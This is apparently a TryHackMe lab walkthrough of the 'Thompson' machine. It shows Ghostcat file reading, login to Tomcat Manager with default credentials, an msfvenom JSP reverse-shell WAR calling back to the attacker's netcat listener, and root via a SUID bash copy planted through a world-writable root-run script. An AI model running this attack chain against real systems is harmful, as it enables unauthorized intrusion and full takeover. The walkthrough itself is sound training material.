# Thompson : TryHackMe

> A beginner Linux challenge involving network reconnaissance, web enumeration, credential discovery, and privilege escalation.

| Category | Details |
| --- | --- |
| Difficulty | Easy |
| Target | Thompson |
| Skills | Enumeration, Web, Linux, Privilege Escalation |
| Tools | Nmap, FFUF, gobuster,AJP shooter, netcat, curl,MSF venom |
| Operating System | Linux |

## Reconnaissance

I started by scanning the target to identify open ports and determine which services were running.

```bash
nmap -A -p- <Target-ip>
```

The scan identified three open ports.

```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 fc:05:24:81:98:7e:b8:db:05:92:a6:e7:8e:b0:21:11 (RSA)
|   256 60:c8:40:ab:b0:09:84:3d:46:64:61:13:fa:bc:1f:be (ECDSA)
|_  256 b5:52:7e:9c:01:9b:98:0c:73:59:20:35:ee:23:f1:a5 (ED25519)
8009/tcp open  ajp13   Apache Jserv (Protocol v1.3)
|_ajp-methods: Failed to get a valid response for the OPTION request
8080/tcp open  http    Apache Tomcat 8.5.5
|_http-open-proxy: Proxy might be redirecting requests
| http-methods: 
|_  Supported Methods: GET HEAD POST
|_http-title: Apache Tomcat/8.5.5
```

SSH (22) was available for secure remote access to the target, AJP13 (8009) allowed communication between the web server and Tomcat, while HTTP (8080) indicated that an Apache Tomcat web server was running and hosting web applications.

I decided to investigate the website first because web services can expose information that may help identify an entry point.

## Enumeration

![Target enumeration showing Apache Tomcat service](../images/thompson/6b0cc9ef-3c42-401e-b2e8-97441f92a5e5.png)

### Web Enumeration

The Nmap scan revealed that Apache Tomcat 8.5.5 was running on port 8080. Tomcat is a Java-based web application server used to host and run Java applications, including Servlets and JSP pages.

Since the target was running an Apache Tomcat web server on port 8080, I visited the web page to inspect its contents. The default Tomcat page did not reveal much useful information, so I proceeded with directory and file enumeration to discover additional resources and applications hosted on the server.

I performed directory and file enumeration using FFUF and Gobuster to discover hidden directories and resources hosted on the Tomcat server. However, neither tool returned any useful results, so I moved on to investigate the exposed AJP service on port 8009.

### Investigating the AJP service

Since directory enumeration with FFUF and Gobuster did not reveal any useful results, I turned my attention to the AJP service running on port 8009. AJP (Apache JServ Protocol) is used to allow web servers to communicate with Apache Tomcat and forward requests to Java web applications. Since the target was running an older version of Tomcat (8.5.5) with AJP exposed, I decided to investigate the possibility vulnerability.

AJP is particularly interesting because Apache Tomcat's AJP connector had a known vulnerability called Ghostcat (CVE-2020-1938).

Ghostcat affects certain versions of Apache Tomcat when the AJP connector is enabled and accessible. It occurs because the AJP protocol can allow attackers to request files from the server that should normally be protected from direct HTTP access.

One important example is the WEB-INF directory, which contains application configuration files such as web.xml. Under vulnerable conditions, an attacker can use AJP to read these files without authentication.

The target was running Apache Tomcat 8.5.5, an older version within the affected version range for Ghostcat. Since port 8009 was also exposed, this made Ghostcat a promising vulnerability to investigate.

Why I suspected Ghostcat:

- Tomcat 8.5.5 was running, an affected version.
- The AJP connector was exposed on port 8009.
- Directory enumeration through HTTP had not revealed useful information.
- Ghostcat could potentially provide access to files that were otherwise inaccessible through the web server. This gave me a clear direction for the next stage: testing the AJP connector for unauthorized file access.

> Ghostcat is a vulnerability affecting Tomcat's AJP connector that can allow an unauthenticated attacker to read files from the server through AJP. Depending on the application and its configuration, this can expose sensitive information such as application configuration files. It does not automatically provide `remote command execution,` but the information disclosed may help with further <mark>enumeration and exploitation.</mark>

I decided to test the AJP service to see whether I could read files from the Tomcat installation.

## Exploitation

1. **Getting the exploit from GitHub**

After identifying the exposed AJP connector, I searched for a publicly available exploit for Ghostcat. I found a Python exploit developed by 00theway on GitHub.

Repository:[Ghostcat-CNVD-2020-10487](https://github.com/00theway/Ghostcat-CNVD-2020-10487 )\-10487

The repository contains:

- `ajpShooter.py`: Python script used to exploit the AJP vulnerability.
- `README.md`: Instructions on how to use the exploit.
- Screenshots demonstrating file reading and inclusion.

I cloned the repository and entered its directory:

```shell
git clone https://github.com/00theway/Ghostcat-CNVD-2020-10487
cd Ghostcat-CNVD-2020-10487
```

2. **Understanding the exploit** The main tool we used was `ajpShooter.py`. It communicates with the target's AJP connector and attempts to read or include files from the Tomcat web application.

The exploit supports two main operations:

- read: Reads files from the server.
- eval: Attempts to include and execute a JSP file under the required conditions.

3. **Reading the configuration file**

I used the following command to test the vulnerability:

```shell
python3 ajpShooter.py http://10.146.152.125:8080/ 8009 /WEB-INF/web.xml read
```

Breaking down the command:

| Argument | Explanation |
| --- | --- |
| `python3` | Runs the Python script. |
| [`ajpShooter.py`](http://ajpShooter.py) | The Ghostcat exploit script. |
| [`http://10.146.152.125:8080/`](http://10.146.152.125:8080/) | Target Tomcat web server. |
| `8009` | Target AJP port. |
| `/WEB-INF/web.xml` | Configuration file we wanted to read. |
| `read` | Tells the script to read the requested file. |

The exploit returned:

```plaintext
     _    _         __ _                 _            
      /_\  (_)_ __   / _\ |__   ___   ___ | |_ ___ _ __ 
     //_\\ | | '_ \  \ \| '_ \ / _ \ / _ \| __/ _ \ '__|
    /  _  \| | |_) | _\ \ | | | (_) | (_) | ||  __/ |   
    \_/ \_// | .__/  \__/_| |_|\___/ \___/ \__\___|_|   
         |__/|_|                                        
                                                00theway,just for test
    

[<] 200 200
[<] Accept-Ranges: bytes
[<] ETag: W/"1227-1472673232000"
[<] Last-Modified: Wed, 31 Aug 2016 19:53:52 GMT
[<] Content-Type: application/xml
[<] Content-Length: 1227

<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee"
  xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
  xsi:schemaLocation="http://xmlns.jcp.org/xml/ns/javaee
                      http://xmlns.jcp.org/xml/ns/javaee/web-app_3_1.xsd"
  version="3.1"
  metadata-complete="true">

  <display-name>Welcome to Tomcat</display-name>
  <description>
     Welcome to Tomcat
  </description>

</web-app>
```

It then displayed the contents of `WEB-INF/web.xml`, confirming that we could read a file that would normally be protected from direct HTTP access.

### 4\. Understanding what we achieved

The `web.xml` file is an important Java web application configuration file. It can contain servlet mappings, application settings, and security configurations.

In this case, successfully retrieving the file demonstrated unauthorized file disclosure through the AJP connector, consistent with the Ghostcat vulnerability (CVE-2020-1938).

Ghostcat does not automatically provide a remote shell. Its file-reading and file-inclusion capabilities are separate from remote code execution, which requires additional conditions.

### **Enumerating Tomcat Manager and Obtaining a Reverse Shell**

The next step was Tomcat Manager enumeration.

After testing the AJP vulnerability, I returned to the Tomcat web server and inspected the Manager endpoint using `curl`.

```bash
curl -i http://10.146.152.125:8080/manager/html
```

The HTTP response revealed credentials for the Tomcat Manager. I used these credentials to authenticate to the Manager interface.

```shell
$ curl -i http://10.146.152.125:8080/manager/html

HTTP/1.1 401
Cache-Control: private
WWW-Authenticate: Basic realm="Tomcat Manager Application"
Content-Type: text/html;charset=ISO-8859-1
Content-Length: 2473

401 Unauthorized

You are not authorized to view this page.

If you have not changed any configuration files, please examine
conf/tomcat-users.xml in your installation.

For example, to add the manager-gui role to a user named tomcat
with a password of s3cret, add the following to the configuration:

<role rolename="manager-gui"/>
<user username="tomcat" password="s3cret" roles="manager-gui"/>
```

When I accessed `/manager/html`, the server returned a `401 Unauthorized` response. However, the response body included an example Tomcat configuration containing a username (`tomcat`) and password (`s3cret`) with the `manager-gui` role.

I decided to try these example credentials in the Tomcat Manager login page. Surprisingly, they worked, giving me access to the Tomcat Web Application Manager. From there, I could see the deployed applications and the option to upload and deploy a WAR file, which provided a way to gain a reverse shell on the target.

```plaintext
username="tomcat" password="s3cret" roles="manager-gui"
```

This gave me access to the Tomcat management dashboard, where I discovered the option to deploy WAR files.

![Apache Tomcat Manager dashboard WAR deployment section](../images/thompson/b7d8c294-bba6-4e10-b37a-007641265b18.png)

Our next steps were:

1. Log in to Tomcat Manager using the discovered credentials.
2. Prepare a malicious WAR file containing a JSP reverse shell.
3. Upload and deploy the WAR file.
4. Start a Netcat listener to receive the connection.
5. Access the deployed application and obtain a reverse shell as tomcat.

### **Generating a WAR payload with MSFvenom**

After accessing Tomcat Manager, I used MSFvenom to generate a WAR file containing a Java JSP reverse shell. The WAR file could then be deployed through the Tomcat Manager interface.

I ran:

```shell
msfvenom -p java/jsp_shell_reverse_tcp LHOST=<attacke-ip> LPORT=4444 -f war -o shell.war
```

**Breaking down the command:**

| Argument | Explanation |
| --- | --- |
| `msfvenom` | Metasploit payload-generation tool. |
| `-p` | Specifies the payload. |
| `java/jsp_shell_reverse_tcp` | Java JSP reverse-shell payload. |
| `LHOST=`&lt;attacker-ip> | IP address of my attacking machine. |
| `LPORT=4444` | Port where my machine listens for the connection. |
| `-f war` | Generates the payload in WAR format. |
| `-o shell.war` | Saves the generated payload as `shell.war`. |

What is a WAR file?

WAR stands for Web Application Archive. It is a package format used to deploy Java web applications on servers such as Apache Tomcat.

### **Starting a Netcat listener**

Before deploying the payload, I opened another terminal and started a listener:

```shell
nc -lvnp 4444
```

- \-l: Listen for incoming connections.
- \-v: Verbose output.
- \-n: Disable DNS resolution.
- \-p 4444: Listen on port 4444. This listener waits for the target server to connect back to my machine.

![Netcat listener waiting for reverse shell connection](../images/thompson/7eea1d29-ea3a-40e2-bd41-ae9845126b40.png)

**The next step:** Uploading `shell.war` through Tomcat Manager, deploying it, and triggering the application to receive the reverse shell.

```shell
curl -i http://<target-ip>:8080/shell/
```

this will trigger the reverse shell u can do it inside the manager page too.

![Reverse shell connection received after triggering shell.war](../images/thompson/cb180a9b-3303-4d2e-a0a8-484efa9d72a7.png)

After obtaining the reverse shell, I upgraded the TTY to get a more interactive terminal. The initial reverse shell had limited functionality, so upgrading it made it easier to execute commands and navigate the system.

### **Upgrading the TTY**

I first checked whether Python was available on the target:

```shell
python -c 'import pty; pty.spawn("/bin/bash")' 
```

This spawned a Bash shell with a pseudo-terminal (PTY), providing a more interactive shell experience.

Why upgrade the TTY?

A basic reverse shell often lacks:

- Proper terminal interaction.
- Command history and arrow-key support.
- Better handling of interactive programs.
- Proper terminal behavior when running commands. Upgrading the TTY makes post-exploitation enumeration easier and more convenient.

Upgrading the TTY makes post-exploitation enumeration easier and more convenient.

### Retrieving the User Flag

After upgrading the TTY, I started exploring the user's home directory at `/home/jack`. I discovered a file named `user.txt`, which contained the user flag.

I read its contents using:

```bash
cat /home/jack/user.txt
```

This successfully retrieved the user flag, confirming that I had obtained the first objective of the machine.

![Retrieving user.txt flag from jack home directory](../images/thompson/e589a21c-7b38-4ce3-8912-c56e21b8e039.png)

## Privilege Escalation

### After retrieving the user flag, I began looking for possible privilege-escalation opportunities.

While exploring `/home/jack`, I discovered an interesting script named [`id.sh`](http://id.sh):

```plaintext
ls -la /home/jack
```

The script had the following permissions:

```plaintext
-rwxrwxrwx 1 jack jack 26 ... id.sh
```

The `777` permissions meant that any user could read, modify, and execute the script, including our `tomcat` user.

I inspected its contents:

```plaintext
cat /home/jack/id.sh
```

```plaintext
#!/bin/bash
id > test.txt
```

The script executes the `id` command and writes its output to `test.txt`.

When I checked `test.txt`, I found:

```plaintext
cat /home/jack/test.txt
```

The output showed `uid=0(root)`, which was an important clue. Although my reverse shell was running as the `tomcat` user, the script's output indicated that it had been executed with root privileges. I also noticed that `id.sh` was writable by everyone, meaning I could modify its contents.

I did not identify the exact mechanism responsible for executing the script, but the results showed that a privileged process was running it as root. This meant I could replace the original commands with my own and potentially use the script's execution to escalate my privileges.

![Inspecting writable script executed by root](../images/thompson/bf88f3a7-510b-4edb-b2e7-124c4717bf71.png)

### **Exploiting the Writable Script**

I replaced the original script with commands that copied Bash into `/tmp` and enabled the SUID permission:

```plaintext
cat > /home/jack/id.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +s /tmp/rootbash
EOF
```

The existing privileged process executed the modified script, creating `/tmp/rootbash` with root ownership and SUID permissions.

I verified this using:

```plaintext
ls -l /tmp/rootbash
```

The output showed:

```plaintext
-rwsr-sr-x 1 root root 1037528 ... /tmp/rootbash
```

The `s` in the permissions indicated that the SUID bit was enabled.

**Getting Root Access**

The script copied the Bash executable to `/tmp/rootbash` and then used `chmod +s` to set the SUID permission on the copied file. Since the script was executed with root privileges, the new Bash copy was owned by root and had the SUID bit enabled.

This meant that when I executed `/tmp/rootbash`, it could run with the file owner's privileges. I used the `-p` option to prevent Bash from dropping its elevated privileges:

```bash
/tmp/rootbash -p
```

After executing it, I checked my identity using `id` to verify whether I had successfully obtained root access.

Then I verified my privileges:

```plaintext
id
whoami
```

The output confirmed that I had successfully escalated from the `tomcat` user to `root`.

**The vulnerability:** A world-writable script was executed by a privileged root process. This allowed us to modify the script and execute arbitrary commands with root privileges.

![Exploiting world-writable script for root privileges](../images/thompson/57a1a23d-64a9-49f5-a9b2-2f21ecf169b4.png)

### Retrieving the Root Flag

After successfully escalating privileges to root, I navigated to the root user's home directory and searched for the final flag.

I used:

```bash
cd /root
ls -la
```

I found `root.txt` and read its contents:

```bash
cat /root/root.txt
```

This revealed the root flag, confirming that I had successfully obtained full root access and completed the machine.

![Retrieving root.txt flag after privilege escalation](../images/thompson/4812c929-1108-4ee9-8fe9-e1bed5b7705b.png)

## Conclusion

This challenge demonstrated how an exposed AJP connector and weak Tomcat Manager credentials can lead to initial access, and how a poorly configured writable script can be abused for privilege escalation.

The attack started with network reconnaissance, where I discovered SSH, AJP, and Apache Tomcat running on ports 22, 8009, and 8080. After identifying the Tomcat version, I investigated the AJP connector and used the Ghostcat vulnerability to read the server's `WEB-INF/web.xml` configuration file.

I then enumerated the Tomcat Manager interface and tested the example credentials found in the server's response. They worked, allowing me to access the Manager and deploy a malicious WAR file. By triggering the deployed application, I obtained a reverse shell as the `tomcat` user.

For privilege escalation, I discovered that `/home/jack/id.sh` was writable by everyone and that its output showed it was being executed with root privileges. I replaced its contents with commands that created a root-owned Bash copy with the SUID permission enabled. Executing that copy with `-p` allowed me to obtain a root shell and retrieve the root flag.

### What I Learned

- How to enumerate services and identify potentially vulnerable software.
- How an exposed AJP connector can be abused through the Ghostcat vulnerability to read server files.
- How weak Tomcat Manager credentials can provide access to application deployment.
- How to generate and deploy a WAR reverse-shell payload.
- Why upgrading a basic reverse shell to a TTY makes further interaction easier.
- How world-writable scripts executed with elevated privileges can lead to privilege escalation.
- How SUID permissions work and how Bash's `-p` option preserves elevated privileges.
